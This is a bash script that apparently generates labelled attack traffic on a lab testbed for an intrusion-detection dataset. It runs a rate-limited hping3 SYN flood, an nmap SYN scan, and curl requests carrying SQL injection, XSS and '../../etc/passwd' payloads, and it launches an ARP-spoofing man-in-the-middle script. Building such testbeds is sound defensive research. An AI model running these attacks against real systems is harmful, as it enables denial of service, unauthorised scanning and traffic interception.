#!/usr/bin/env bash
# v2 real attack tools for the self-built class table; per-round parameter randomisation.
# usage: attacks.sh <LABEL> <duration_s> <root_dir> <victim_ip> <peer_ip> <http_port> [round]
set -u
LABEL="$1"; DUR="$2"; ROOT="$3"; VIP="$4"; PEER="$5"; PORT="$6"; ROUND="${7:-1}"
SUDO() { echo "$TB_PI_PASSWORD" | sudo -S -p '' "$@"; }
END=$((SECONDS + DUR))
R=$ROUND

case "$LABEL" in
  DDoS)
    # hping3 SYN flood; port and rate vary per round (30..500 pps), bounded by count/timeout
    ports=(443 8080 80 8000 9000); p=${ports[$(( (R - 1) % 5 ))]}
    rates=(u2000 u4000 u6000 u10000 u20000 u33333)
    pps=(500 250 167 100 50 30)
    ri=$(( (R - 1) % 6 )); iv=${rates[$ri]}; rate=${pps[$ri]}
    cnt=$(( rate * DUR + 60 ))
    echo "$TB_PI_PASSWORD" | sudo -S -p '' timeout "$DUR" \
      hping3 -S -p "$p" -i "$iv" -c "$cnt" "$VIP" \
      >"$ROOT/logs/attack_DDoS.log" 2>&1 || true
    echo "DDOS_PARAMS port=$p rate=${rate}pps interval=$iv count=$cnt" >>"$ROOT/logs/attack_DDoS.log"
    ;;
  Information_Gathering)
    # nmap TCP SYN scan; port range and max-rate vary per round
    # scaled so the scan keeps running for the whole attack slot (timeout-bounded)
    ranges=("1-1024" "1-2048" "20-1500" "500-2000")
    rg=${ranges[$(( (R - 1) % 4 ))]}
    mr=(40 70 100); rate=${mr[$(( (R - 1) % 3 ))]}
    echo "$TB_PI_PASSWORD" | sudo -S -p '' timeout "$DUR" \
      nmap -sS -T3 -Pn --max-rate "$rate" -p "$rg" "$VIP" \
      >"$ROOT/logs/attack_Information_Gathering.log" 2>&1 || true
    echo "SCAN_PARAMS range=$rg max_rate=$rate" >>"$ROOT/logs/attack_Information_Gathering.log"
    ;;
  Injection)
    # SQLi / XSS literals sent by a real HTTP client; random padding so request length
    # overlaps the benign background; server returns 404 (never executes).
    ivals=(0.7 1.0 0.5 1.4); iv=${ivals[$(( (R - 1) % 4 ))]}
    payloads=("id=1%20OR%201=1" "q=%27%20UNION%20SELECT%20username,password%20FROM%20users--"
              "c=%3Cscript%3Ealert(1)%3C/script%3E" "p=admin%27--" "f=../../etc/passwd")
    i=0
    # v6: log each injected request's send interval [t0,t1] for event-grounded labels
    EVF="${INJ_EVENTS_OUT:-$ROOT/logs/attack_Injection_events.log}"
    mkdir -p "$(dirname "$EVF")" 2>/dev/null || true
    : > "$EVF"
    while [ "$SECONDS" -lt "$END" ]; do
      p="${payloads[$((i % ${#payloads[@]}))]}"
      l=$((RANDOM % 36))
      pad=$(printf 'x%.0s' $(seq 1 "$l") 2>/dev/null || true)
      t0=$(date +%s.%N)
      curl -s -m 2 -o /dev/null -A "tb-injection-client" \
        "http://$VIP:$PORT/search?$p&pad=$pad" >/dev/null 2>&1 || true
      t1=$(date +%s.%N)
      printf 'INJ_REQ %s %s\n' "$t0" "$t1" >> "$EVF"
      i=$((i + 1)); sleep "$iv"
    done
    echo "INJECTION_DONE requests=$i interval=$iv" >"$ROOT/logs/attack_Injection.log"
    ;;
  MITM)
    # Directed unicast ARP spoof (all guardrails inside mitm_arp.py) + peer->victim
    # traffic that gets redirected to the attacker MAC. Rate varies per round.
    mrates=(0.4 0.8 0.6 1.0); mrate=${mrates[$(( (R - 1) % 4 ))]}
    SUDO ip netns exec tb_peer bash -c "
      end=\$((SECONDS + $DUR))
      while [ \$SECONDS -lt \$end ]; do
        curl -s -m 2 -o /dev/null http://$VIP:$PORT/ >/dev/null 2>&1 &
        ping -c 1 -W 1 $VIP >/dev/null 2>&1 &
        sleep 0.9
      done
      wait" >"$ROOT/logs/mitm_peer_traffic.log" 2>&1 &
    PEER_PID=$!
    SUDO python3 "$ROOT/scripts/mitm_arp.py" \
      --config "$ROOT/mitm_config.json" --duration "$DUR" --rate "$mrate" --max-frames 400 \
      --stop-file "$ROOT/STOP" --guard-ping 192.168.1.102 \
      --log "$ROOT/results/mitm_guard.jsonl" \
      >"$ROOT/logs/attack_MITM.log" 2>&1 || true
    wait "$PEER_PID" 2>/dev/null || true
    echo "MITM_PARAMS rate=$mrate" >"$ROOT/logs/attack_MITM_params.log"
    ;;
  Normal)
    sleep "$DUR"
    ;;
  *)
    echo "unknown label $LABEL"; exit 2 ;;
esac
echo "ATTACK_DONE label=$LABEL duration=$DUR round=$ROUND"
